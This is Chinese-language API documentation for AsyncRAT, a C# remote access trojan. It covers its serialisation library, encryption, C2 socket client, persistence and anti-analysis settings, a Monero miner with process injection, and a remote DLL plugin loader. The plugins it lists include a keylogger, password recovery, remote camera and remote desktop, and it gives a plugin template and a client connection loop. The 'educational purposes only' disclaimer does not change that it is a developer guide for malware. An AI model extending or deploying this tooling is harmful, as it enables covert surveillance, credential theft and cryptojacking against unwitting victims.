# AsyncRAT C# - 完整 API 文档

## 目录
1. [MessagePack 库](#messagepack-库)
2. [Client 核心组件](#client-核心组件)
3. [Server 核心组件](#server-核心组件)
4. [加密算法](#加密算法)
5. [插件系统](#插件系统)
6. [辅助工具](#辅助工具)

---

## MessagePack 库

MessagePack 是一个高效的二进制序列化库，用于在客户端和服务器之间传输数据。

### MsgPack 类

`MsgPack` 是核心序列化类，支持多种数据类型的编码和解码。

#### 命名空间
```csharp
MessagePackLib.MessagePack
```

#### 主要属性

| 属性 | 类型 | 描述 |
|------|------|------|
| `AsString` | `String` | 获取或设置字符串值 |
| `AsInteger` | `Int64` | 获取或设置整数值 |
| `AsFloat` | `Double` | 获取或设置浮点值 |
| `AsArray` | `MsgPackArray` | 获取数组访问器 |
| `ValueType` | `MsgPackType` | 获取当前值的类型 |

#### 主要方法

##### SetAsString
设置当前对象为字符串类型。

**签名:**
```csharp
public void SetAsString(String value)
```

**参数:**
- `value` (String): 要设置的字符串值

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsString("Hello World");
```

---

##### SetAsInteger
设置当前对象为整数类型。

**签名:**
```csharp
public void SetAsInteger(Int64 value)
```

**参数:**
- `value` (Int64): 要设置的整数值

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsInteger(12345);
```

---

##### SetAsFloat
设置当前对象为浮点类型。

**签名:**
```csharp
public void SetAsFloat(Double value)
```

**参数:**
- `value` (Double): 要设置的浮点值

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsFloat(3.14159);
```

---

##### SetAsBytes
设置当前对象为二进制数据。

**签名:**
```csharp
public void SetAsBytes(byte[] value)
```

**参数:**
- `value` (byte[]): 要设置的字节数组

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
byte[] data = new byte[] { 0x01, 0x02, 0x03 };
msgpack.SetAsBytes(data);
```

---

##### GetAsString
获取当前对象的字符串表示。

**签名:**
```csharp
public String GetAsString()
```

**返回值:**
- `String`: 对象的字符串表示，如果为 null 则返回空字符串

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsString("Test");
string result = msgpack.GetAsString(); // "Test"
```

---

##### GetAsInteger
获取当前对象的整数值，支持类型转换。

**签名:**
```csharp
public Int64 GetAsInteger()
```

**返回值:**
- `Int64`: 对象的整数表示

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsString("123");
long result = msgpack.GetAsInteger(); // 123
```

---

##### GetAsBytes
获取当前对象的字节数组表示。

**签名:**
```csharp
public byte[] GetAsBytes()
```

**返回值:**
- `byte[]`: 对象的字节数组表示

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsString("Hello");
byte[] data = msgpack.GetAsBytes();
```

---

##### ForcePathObject
强制创建或获取指定路径的对象。

**签名:**
```csharp
public MsgPack ForcePathObject(string path)
```

**参数:**
- `path` (string): 对象路径，支持 `.`、`/`、`\` 作为分隔符

**返回值:**
- `MsgPack`: 指定路径的 MsgPack 对象

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("User/Name").AsString = "John";
msgpack.ForcePathObject("User/Age").AsInteger = 25;
```

---

##### Encode2Bytes
将 MsgPack 对象编码为字节数组（包含压缩）。

**签名:**
```csharp
public byte[] Encode2Bytes()
```

**返回值:**
- `byte[]`: 压缩后的字节数组

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Packet").AsString = "ping";
byte[] encoded = msgpack.Encode2Bytes();
```

---

##### DecodeFromBytes
从字节数组解码 MsgPack 对象（包含解压缩）。

**签名:**
```csharp
public void DecodeFromBytes(byte[] bytes)
```

**参数:**
- `bytes` (byte[]): 要解码的字节数组

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
byte[] data = receivedData;
msgpack.DecodeFromBytes(data);
string packetType = msgpack.ForcePathObject("Packet").AsString;
```

---

##### FindObject
在当前对象的子对象中查找指定名称的对象。

**签名:**
```csharp
public MsgPack FindObject(string name)
```

**参数:**
- `name` (string): 要查找的对象名称（不区分大小写）

**返回值:**
- `MsgPack`: 找到的对象，如果不存在则返回 `null`

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
MsgPack userObj = msgpack.FindObject("User");
if (userObj != null)
{
    string userName = userObj.AsString;
}
```

---

##### Add (Map)
向 Map 类型对象添加键值对。

**签名:**
```csharp
public void Add(string key, String value)
public void Add(string key, int value)
```

**参数:**
- `key` (string): 键名
- `value` (String/int): 值

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.Add("Name", "Alice");
msgpack.Add("Age", 30);
```

---

##### LoadFileAsBytes
从文件加载二进制数据。

**签名:**
```csharp
public bool LoadFileAsBytes(string fileName)
```

**参数:**
- `fileName` (string): 文件路径

**返回值:**
- `bool`: 成功返回 `true`，否则返回 `false`

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
if (msgpack.LoadFileAsBytes("data.bin"))
{
    // 文件成功加载
}
```

---

##### SaveBytesToFile
将当前对象的字节数据保存到文件。

**签名:**
```csharp
public bool SaveBytesToFile(string fileName)
```

**参数:**
- `fileName` (string): 文件路径

**返回值:**
- `bool`: 成功返回 `true`，否则返回 `false`

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.SetAsBytes(someData);
msgpack.SaveBytesToFile("output.bin");
```

---

### MsgPackArray 类

用于访问 MsgPack 数组类型的辅助类。

#### 主要方法

##### Add
向数组添加元素。

**签名:**
```csharp
public MsgPack Add()
public MsgPack Add(String value)
public MsgPack Add(Int64 value)
public MsgPack Add(Double value)
```

**返回值:**
- `MsgPack`: 新添加的元素

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.AsArray.Add("Item 1");
msgpack.AsArray.Add(123);
msgpack.AsArray.Add(3.14);
```

---

##### 索引器访问

**签名:**
```csharp
public MsgPack this[int index] { get; }
```

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.AsArray.Add("First");
msgpack.AsArray.Add("Second");
string first = msgpack.AsArray[0].AsString; // "First"
```

---

##### Length

获取数组长度。

**签名:**
```csharp
public int Length { get; }
```

**示例:**
```csharp
int count = msgpack.AsArray.Length;
```

---

### BytesTools 类

提供字节数组处理工具方法。

#### 主要方法

##### GetUtf8Bytes
将字符串转换为 UTF-8 字节数组。

**签名:**
```csharp
public static byte[] GetUtf8Bytes(String s)
```

**参数:**
- `s` (String): 要转换的字符串

**返回值:**
- `byte[]`: UTF-8 编码的字节数组

**示例:**
```csharp
byte[] data = BytesTools.GetUtf8Bytes("Hello");
```

---

##### GetString
将 UTF-8 字节数组转换为字符串。

**签名:**
```csharp
public static String GetString(byte[] utf8Bytes)
```

**参数:**
- `utf8Bytes` (byte[]): UTF-8 编码的字节数组

**返回值:**
- `String`: 转换后的字符串

**示例:**
```csharp
string text = BytesTools.GetString(utf8Bytes);
```

---

##### SwapBytes
交换字节数组的字节顺序（大小端转换）。

**签名:**
```csharp
public static byte[] SwapBytes(byte[] v)
```

**参数:**
- `v` (byte[]): 要交换的字节数组

**返回值:**
- `byte[]`: 字节顺序反转后的数组

**示例:**
```csharp
byte[] original = new byte[] { 0x01, 0x02, 0x03, 0x04 };
byte[] swapped = BytesTools.SwapBytes(original); // { 0x04, 0x03, 0x02, 0x01 }
```

---

##### BytesAsHexString
将字节数组转换为十六进制字符串。

**签名:**
```csharp
public static String BytesAsHexString(byte[] bytes)
```

**参数:**
- `bytes` (byte[]): 要转换的字节数组

**返回值:**
- `String`: 十六进制字符串表示

**示例:**
```csharp
byte[] data = new byte[] { 0x0A, 0x1B, 0x2C };
string hex = BytesTools.BytesAsHexString(data); // "0A 1B 2C "
```

---

### Zip 类

提供数据压缩和解压缩功能。

#### 主要方法

##### Compress
使用 GZip 压缩字节数组。

**签名:**
```csharp
public static byte[] Compress(byte[] input)
```

**参数:**
- `input` (byte[]): 要压缩的数据

**返回值:**
- `byte[]`: 压缩后的数据（包含 4 字节长度头）

**示例:**
```csharp
byte[] original = new byte[] { /* data */ };
byte[] compressed = Zip.Compress(original);
```

---

##### Decompress
解压缩 GZip 压缩的字节数组。

**签名:**
```csharp
public static byte[] Decompress(byte[] input)
```

**参数:**
- `input` (byte[]): 压缩的数据

**返回值:**
- `byte[]`: 解压缩后的原始数据

**示例:**
```csharp
byte[] compressed = receivedData;
byte[] decompressed = Zip.Decompress(compressed);
```

---

## Client 核心组件

### Settings 类

客户端配置管理类，包含所有客户端设置。

#### 命名空间
```csharp
Client
```

#### 主要属性

| 属性 | 类型 | 描述 |
|------|------|------|
| `Ports` | `string` | 服务器端口列表（逗号分隔） |
| `Hosts` | `string` | 服务器主机列表（逗号分隔） |
| `Version` | `string` | 客户端版本号 |
| `Install` | `string` | 是否安装到系统（"true"/"false"） |
| `InstallFolder` | `string` | 安装文件夹（如 "AppData"） |
| `InstallFile` | `string` | 安装文件名 |
| `Key` | `string` | 加密密钥 |
| `MTX` | `string` | 互斥量名称 |
| `Certificate` | `string` | 服务器证书 |
| `ServerCertificate` | `X509Certificate2` | 服务器 X509 证书对象 |
| `Anti` | `string` | 反分析开关 |
| `aes256` | `Aes256` | AES-256 加密对象 |
| `Pastebin` | `string` | Pastebin URL（用于动态配置） |
| `BDOS` | `string` | BDOS 设置 |
| `Hwid` | `string` | 硬件 ID |
| `Delay` | `string` | 延迟时间（秒） |
| `Group` | `string` | 客户端分组 |

#### 主要方法

##### InitializeSettings
初始化客户端设置（解密配置）。

**签名:**
```csharp
public static bool InitializeSettings()
```

**返回值:**
- `bool`: 成功返回 `true`，失败返回 `false`

**示例:**
```csharp
if (Settings.InitializeSettings())
{
    // 设置初始化成功
    string serverHost = Settings.Hosts;
}
```

---

### ClientSocket 类

客户端网络通信核心类，处理与服务器的连接和数据传输。

#### 命名空间
```csharp
Client.Connection
```

#### 主要属性

| 属性 | 类型 | 描述 |
|------|------|------|
| `TcpClient` | `Socket` | TCP 套接字对象 |
| `SslClient` | `SslStream` | SSL 加密流 |
| `IsConnected` | `bool` | 连接状态标志 |
| `Interval` | `int` | Ping 间隔值 |
| `ActivatePong` | `bool` | Pong 激活标志 |

#### 主要方法

##### InitializeClient
初始化并连接到服务器。

**签名:**
```csharp
public static void InitializeClient()
```

**功能:**
- 创建 TCP 套接字
- 支持 DNS 解析和多服务器随机连接
- 建立 SSL/TLS 加密连接
- 发送客户端信息
- 启动心跳检测

**示例:**
```csharp
ClientSocket.InitializeClient();
while (!ClientSocket.IsConnected)
{
    Thread.Sleep(5000);
    ClientSocket.InitializeClient();
}
```

---

##### Send
发送数据到服务器。

**签名:**
```csharp
public static void Send(byte[] msg)
```

**参数:**
- `msg` (byte[]): 要发送的数据

**功能:**
- 线程安全的数据发送
- 自动添加数据长度头（4 字节）
- 大数据分块传输（超过 1MB）

**示例:**
```csharp
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Packet").AsString = "ping";
ClientSocket.Send(msgpack.Encode2Bytes());
```

---

##### Reconnect
断开当前连接并清理资源。

**签名:**
```csharp
public static void Reconnect()
```

**功能:**
- 释放 SSL 流
- 关闭套接字
- 停止定时器
- 设置连接状态为 false

**示例:**
```csharp
if (connectionError)
{
    ClientSocket.Reconnect();
    ClientSocket.InitializeClient();
}
```

---

### Packet 类

处理接收到的数据包。

#### 命名空间
```csharp
Client.Handle_Packet
```

#### 主要方法

##### Read
读取并处理接收到的数据包。

**签名:**
```csharp
public static void Read(object data)
```

**参数:**
- `data` (object): 字节数组数据

**功能:**
- 解码 MsgPack 数据
- 根据 Packet 字段路由到不同的处理器
- 处理插件加载请求
- 处理 pong 响应

**示例:**
```csharp
byte[] receivedData = /* 接收到的数据 */;
Thread thread = new Thread(new ParameterizedThreadStart(Packet.Read));
thread.Start(receivedData);
```

---

##### Error
发送错误信息到服务器日志。

**签名:**
```csharp
public static void Error(string ex)
```

**参数:**
- `ex` (string): 错误消息

**示例:**
```csharp
try
{
    // 执行操作
}
catch (Exception ex)
{
    Packet.Error(ex.Message);
}
```

---

## 加密算法

### Aes256 类

AES-256 加密类，提供加密和解密功能，包含 HMAC-SHA256 消息认证。

#### 命名空间
```csharp
Client.Algorithm
```

#### 构造函数

##### Aes256
使用主密钥初始化 AES-256 加密对象。

**签名:**
```csharp
public Aes256(string masterKey)
```

**参数:**
- `masterKey` (string): 主密钥字符串

**功能:**
- 使用 PBKDF2 (50000 迭代) 从主密钥派生加密密钥和认证密钥
- 生成 32 字节的加密密钥
- 生成 64 字节的 HMAC 认证密钥

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey123");
```

---

#### 主要方法

##### Encrypt (String)
加密字符串。

**签名:**
```csharp
public string Encrypt(string input)
```

**参数:**
- `input` (string): 要加密的字符串

**返回值:**
- `string`: Base64 编码的加密数据

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey");
string encrypted = aes.Encrypt("Hello World");
```

---

##### Encrypt (Bytes)
加密字节数组。

**签名:**
```csharp
public byte[] Encrypt(byte[] input)
```

**参数:**
- `input` (byte[]): 要加密的数据

**返回值:**
- `byte[]`: 加密数据，格式为 `[HMAC(32字节)][IV(16字节)][密文]`

**安全特性:**
- 使用 AES-256-CBC 模式
- 随机生成 IV（初始化向量）
- HMAC-SHA256 消息认证码
- PKCS7 填充

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey");
byte[] data = new byte[] { 0x01, 0x02, 0x03 };
byte[] encrypted = aes.Encrypt(data);
```

---

##### Decrypt (String)
解密字符串。

**签名:**
```csharp
public string Decrypt(string input)
```

**参数:**
- `input` (string): Base64 编码的加密数据

**返回值:**
- `string`: 解密后的字符串

**异常:**
- `CryptographicException`: HMAC 验证失败时抛出

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey");
string decrypted = aes.Decrypt(encryptedString);
```

---

##### Decrypt (Bytes)
解密字节数组。

**签名:**
```csharp
public byte[] Decrypt(byte[] input)
```

**参数:**
- `input` (byte[]): 加密的数据

**返回值:**
- `byte[]`: 解密后的原始数据

**异常:**
- `CryptographicException`: HMAC 验证失败时抛出

**安全特性:**
- 自动验证 HMAC（防止篡改）
- 提取 IV
- 解密密文

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey");
try
{
    byte[] decrypted = aes.Decrypt(encryptedData);
}
catch (CryptographicException)
{
    // HMAC 验证失败，数据可能被篡改
}
```

---

## Server 核心组件

### Settings 类

服务器端配置和全局状态管理。

#### 命名空间
```csharp
Server
```

#### 主要属性

| 属性 | 类型 | 描述 |
|------|------|------|
| `Blocked` | `List<string>` | 被阻止的客户端列表 |
| `LockBlocked` | `object` | 阻止列表的线程锁 |
| `SentValue` | `long` | 发送字节数统计 |
| `ReceivedValue` | `long` | 接收字节数统计 |
| `LockReceivedSendValue` | `object` | 统计数据的线程锁 |
| `CertificatePath` | `string` | 服务器证书路径 |
| `ServerCertificate` | `X509Certificate2` | 服务器 X509 证书 |
| `Version` | `string` | 服务器版本号 |
| `LockListviewClients` | `object` | 客户端列表视图的线程锁 |
| `LockListviewLogs` | `object` | 日志列表视图的线程锁 |
| `LockListviewThumb` | `object` | 缩略图列表视图的线程锁 |
| `ReportWindow` | `bool` | 报告窗口状态 |
| `ReportWindowClients` | `List<Clients>` | 报告窗口客户端列表 |
| `LockReportWindowClients` | `object` | 报告窗口客户端列表的线程锁 |

**线程安全:**
所有共享资源都提供了对应的锁对象，确保多线程环境下的数据一致性。

**示例:**
```csharp
// 线程安全地访问阻止列表
lock (Settings.LockBlocked)
{
    Settings.Blocked.Add(clientId);
}

// 线程安全地更新统计数据
lock (Settings.LockReceivedSendValue)
{
    Settings.ReceivedValue += bytesReceived;
}
```

---

### XmrSettings 类

挖矿相关配置（Monero 矿池设置）。

#### 命名空间
```csharp
Server
```

#### 主要属性

| 属性 | 类型 | 描述 |
|------|------|------|
| `Pool` | `string` | 矿池地址 |
| `Wallet` | `string` | 钱包地址 |
| `Pass` | `string` | 矿池密码 |
| `InjectTo` | `string` | 注入目标进程 |
| `Hash` | `string` | 哈希值 |

---

## 插件系统

AsyncRAT 使用动态插件系统，支持在运行时加载和执行功能模块。

### 插件架构

#### 插件加载流程

1. **服务器发送插件请求**
   ```csharp
   MsgPack msgPack = new MsgPack();
   msgPack.ForcePathObject("Packet").SetAsString("plugin");
   msgPack.ForcePathObject("Dll").SetAsString(pluginHash);
   msgPack.ForcePathObject("Msgpack").SetAsBytes(parameters);
   ```

2. **客户端检查插件**
   - 检查注册表中是否已缓存插件
   - 如未缓存，请求服务器发送插件 DLL

3. **服务器发送插件**
   ```csharp
   MsgPack msgPack = new MsgPack();
   msgPack.ForcePathObject("Packet").SetAsString("savePlugin");
   msgPack.ForcePathObject("Hash").SetAsString(hash);
   msgPack.ForcePathObject("Dll").SetAsBytes(dllBytes);
   ```

4. **客户端执行插件**
   - 从注册表加载并解压插件 DLL
   - 动态加载程序集
   - 调用插件的 `Run` 方法

### 插件接口

所有插件必须实现以下接口：

```csharp
namespace Plugin
{
    public class Plugin
    {
        public void Run(
            Socket socket,
            X509Certificate2 certificate,
            string hwid,
            byte[] msgpackBytes,
            string currentApp,
            string mutex,
            string bdos,
            string install)
        {
            // 插件实现
        }
    }
}
```

#### 参数说明

| 参数 | 类型 | 描述 |
|------|------|------|
| `socket` | `Socket` | 客户端套接字 |
| `certificate` | `X509Certificate2` | 服务器证书 |
| `hwid` | `string` | 硬件 ID |
| `msgpackBytes` | `byte[]` | 插件参数（MsgPack 编码） |
| `currentApp` | `string` | 当前应用路径 |
| `mutex` | `string` | 互斥量名称 |
| `bdos` | `string` | BDOS 设置 |
| `install` | `string` | 安装设置 |

### 内置插件列表

1. **Chat** - 聊天功能
2. **Extra** - 额外功能
3. **FileManager** - 文件管理器
4. **FileSearcher** - 文件搜索
5. **LimeLogger** - 键盘记录器
6. **Miscellaneous** - 杂项功能
7. **Options** - 选项设置
8. **ProcessManager** - 进程管理器
9. **Recovery** - 密码恢复
10. **RemoteCamera** - 远程摄像头
11. **RemoteDesktop** - 远程桌面
12. **SendFile** - 文件传输
13. **SendMemory** - 内存传输

### 插件开发示例

```csharp
using System;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using MessagePackLib.MessagePack;

namespace Plugin
{
    public class Plugin
    {
        public void Run(
            Socket socket,
            X509Certificate2 certificate,
            string hwid,
            byte[] msgpackBytes,
            string currentApp,
            string mutex,
            string bdos,
            string install)
        {
            try
            {
                // 解析参数
                MsgPack msgpack = new MsgPack();
                msgpack.DecodeFromBytes(msgpackBytes);
                
                string command = msgpack.ForcePathObject("Command").AsString;
                
                // 执行功能
                switch (command)
                {
                    case "DoSomething":
                        // 实现功能
                        break;
                }
                
                // 发送响应
                MsgPack response = new MsgPack();
                response.ForcePathObject("Packet").AsString = "PluginResponse";
                response.ForcePathObject("Result").AsString = "Success";
                
                // 通过 socket 发送（需要实现发送逻辑）
            }
            catch (Exception ex)
            {
                // 错误处理
            }
        }
    }
}
```

---

## 辅助工具

### 常用工具类和方法

#### HwidGen 类
生成硬件 ID。

```csharp
namespace Client.Helper
{
    public class HwidGen
    {
        public static string HWID()
        {
            // 基于硬件信息生成唯一 ID
        }
    }
}
```

**使用:**
```csharp
string hardwareId = HwidGen.HWID();
```

---

#### Sha256 类
SHA-256 哈希计算。

```csharp
namespace Client.Algorithm
{
    public class Sha256
    {
        public static byte[] ComputeHash(byte[] input)
        {
            // 计算 SHA-256 哈希
        }
    }
}
```

**使用:**
```csharp
byte[] hash = Sha256.ComputeHash(data);
```

---

#### Methods 类
通用辅助方法。

**常用方法:**
```csharp
public static class Methods
{
    // 获取当前活动窗口标题
    public static string GetActiveWindowTitle();
    
    // 其他辅助方法...
}
```

---

## 完整使用示例

### 客户端连接示例

```csharp
using Client;
using Client.Connection;
using MessagePackLib.MessagePack;
using System;
using System.Threading;

class Program
{
    static void Main()
    {
        // 初始化设置
        if (!Settings.InitializeSettings())
        {
            Console.WriteLine("设置初始化失败");
            return;
        }
        
        // 连接到服务器
        while (true)
        {
            if (!ClientSocket.IsConnected)
            {
                ClientSocket.InitializeClient();
                Thread.Sleep(5000);
            }
            else
            {
                // 发送自定义数据
                MsgPack msgpack = new MsgPack();
                msgpack.ForcePathObject("Packet").AsString = "CustomCommand";
                msgpack.ForcePathObject("Data").AsString = "Hello Server";
                ClientSocket.Send(msgpack.Encode2Bytes());
                
                Thread.Sleep(10000);
            }
        }
    }
}
```

---

### 数据序列化示例

```csharp
using MessagePackLib.MessagePack;
using System;

class DataExample
{
    static void SerializeExample()
    {
        // 创建复杂数据结构
        MsgPack msgpack = new MsgPack();
        
        // 添加基本类型
        msgpack.ForcePathObject("User/Name").AsString = "Alice";
        msgpack.ForcePathObject("User/Age").AsInteger = 30;
        msgpack.ForcePathObject("User/Score").AsFloat = 95.5;
        
        // 添加数组
        MsgPack arrayPack = new MsgPack();
        arrayPack.AsArray.Add("Item1");
        arrayPack.AsArray.Add("Item2");
        arrayPack.AsArray.Add("Item3");
        msgpack.ForcePathObject("Items").SetAsBytes(arrayPack.Encode2Bytes());
        
        // 序列化
        byte[] encoded = msgpack.Encode2Bytes();
        
        // 反序列化
        MsgPack decoded = new MsgPack();
        decoded.DecodeFromBytes(encoded);
        
        string name = decoded.ForcePathObject("User/Name").AsString;
        long age = decoded.ForcePathObject("User/Age").AsInteger;
        double score = decoded.ForcePathObject("User/Score").AsFloat;
        
        Console.WriteLine($"Name: {name}, Age: {age}, Score: {score}");
    }
}
```

---

### 加密通信示例

```csharp
using Client.Algorithm;
using System;

class EncryptionExample
{
    static void Main()
    {
        // 初始化加密对象
        Aes256 aes = new Aes256("MySecretMasterKey123");
        
        // 加密字符串
        string plaintext = "This is a secret message";
        string encrypted = aes.Encrypt(plaintext);
        Console.WriteLine($"加密: {encrypted}");
        
        // 解密字符串
        string decrypted = aes.Decrypt(encrypted);
        Console.WriteLine($"解密: {decrypted}");
        
        // 加密二进制数据
        byte[] binaryData = new byte[] { 0x01, 0x02, 0x03, 0x04 };
        byte[] encryptedBytes = aes.Encrypt(binaryData);
        
        // 解密二进制数据
        try
        {
            byte[] decryptedBytes = aes.Decrypt(encryptedBytes);
            Console.WriteLine("解密成功");
        }
        catch (System.Security.Cryptography.CryptographicException)
        {
            Console.WriteLine("HMAC 验证失败，数据可能被篡改");
        }
    }
}
```

---

## 错误处理和最佳实践

### 异常处理

```csharp
try
{
    // 网络操作
    ClientSocket.Send(data);
}
catch (Exception ex)
{
    // 记录错误
    Packet.Error(ex.Message);
    
    // 尝试重连
    ClientSocket.Reconnect();
}
```

### 线程安全

```csharp
// 使用锁保护共享资源
lock (Settings.LockBlocked)
{
    if (!Settings.Blocked.Contains(clientId))
    {
        Settings.Blocked.Add(clientId);
    }
}
```

### 资源清理

```csharp
public void Cleanup()
{
    try
    {
        SslClient?.Dispose();
        TcpClient?.Dispose();
        Ping?.Dispose();
        KeepAlive?.Dispose();
    }
    catch (Exception ex)
    {
        // 记录错误但不抛出
        Console.WriteLine($"清理错误: {ex.Message}");
    }
}
```

---

## 性能优化建议

### 1. 大数据传输
对于大于 1MB 的数据，系统会自动使用分块传输：

```csharp
// 发送大文件
byte[] largeFile = File.ReadAllBytes("largefile.dat");
ClientSocket.Send(largeFile); // 自动分块，每块 50KB
```

### 2. 数据压缩
所有 MsgPack 数据自动使用 GZip 压缩：

```csharp
// 自动压缩和解压缩
byte[] encoded = msgpack.Encode2Bytes(); // 自动压缩
msgpack.DecodeFromBytes(encoded); // 自动解压缩
```

### 3. 连接池
对于高频率操作，重用连接而不是频繁创建：

```csharp
// 保持长连接
if (!ClientSocket.IsConnected)
{
    ClientSocket.InitializeClient();
}
else
{
    // 重用现有连接
    ClientSocket.Send(data);
}
```

---

## 安全注意事项

### 1. 证书验证
客户端验证服务器证书以防止中间人攻击：

```csharp
private static bool ValidateServerCertificate(
    object sender,
    X509Certificate certificate,
    X509Chain chain,
    SslPolicyErrors sslPolicyErrors)
{
    return Settings.ServerCertificate.Equals(certificate);
}
```

### 2. 数据完整性
所有加密数据包含 HMAC 验证：

```csharp
// 加密时自动添加 HMAC
byte[] encrypted = aes.Encrypt(data);

// 解密时自动验证 HMAC
try
{
    byte[] decrypted = aes.Decrypt(encrypted);
}
catch (CryptographicException)
{
    // HMAC 验证失败
}
```

### 3. 密钥派生
使用 PBKDF2 从主密钥派生加密密钥：

```csharp
// 50000 次迭代，增强安全性
using (Rfc2898DeriveBytes derive = new Rfc2898DeriveBytes(masterKey, Salt, 50000))
{
    _key = derive.GetBytes(KeyLength);
    _authKey = derive.GetBytes(AuthKeyLength);
}
```

---

## 故障排除

### 常见问题

#### 1. 连接失败
**问题:** 客户端无法连接到服务器

**解决方案:**
- 检查服务器地址和端口配置
- 验证防火墙设置
- 确认服务器证书配置正确

```csharp
if (!ClientSocket.IsConnected)
{
    // 检查配置
    Console.WriteLine($"Hosts: {Settings.Hosts}");
    Console.WriteLine($"Ports: {Settings.Ports}");
    
    // 尝试重新连接
    ClientSocket.Reconnect();
    ClientSocket.InitializeClient();
}
```

#### 2. 解密失败
**问题:** 数据解密时抛出 CryptographicException

**解决方案:**
- 确认加密密钥一致
- 检查数据是否损坏
- 验证 HMAC 完整性

```csharp
try
{
    string decrypted = aes.Decrypt(encrypted);
}
catch (CryptographicException ex)
{
    Console.WriteLine("解密失败: " + ex.Message);
    // 检查密钥或数据完整性
}
```

#### 3. 插件加载失败
**问题:** 插件无法加载或执行

**解决方案:**
- 检查插件哈希值是否正确
- 验证插件接口实现
- 确认插件依赖项

```csharp
try
{
    Assembly assembly = AppDomain.CurrentDomain.Load(dllBytes);
    Type type = assembly.GetType("Plugin.Plugin");
    if (type == null)
    {
        throw new Exception("插件类型未找到");
    }
}
catch (Exception ex)
{
    Packet.Error("插件加载失败: " + ex.Message);
}
```

---

## 版本历史

- **0.5.8** - 当前服务器版本
- **0.5.7B** - 开发/调试版本

---

## 法律声明

**重要:** 此软件仅用于教育目的。未经授权使用此软件访问或控制他人计算机系统是非法的。使用者需对自己的行为负全部责任。

---

## 许可证

本项目采用 MIT 许可证。详见 LICENSE 文件。

---

## 贡献

如果您想为项目做出贡献，请：
1. Fork 项目
2. 创建功能分支
3. 提交 Pull Request
4. 在 Issue 中说明您的更改

---

## 联系方式

- GitHub: [NYAN-x-CAT/AsyncRAT-C-Sharp](https://github.com/NYAN-x-CAT/AsyncRAT-C-Sharp)
- 作者: NYAN CAT

---

*最后更新: 2025-10-17*
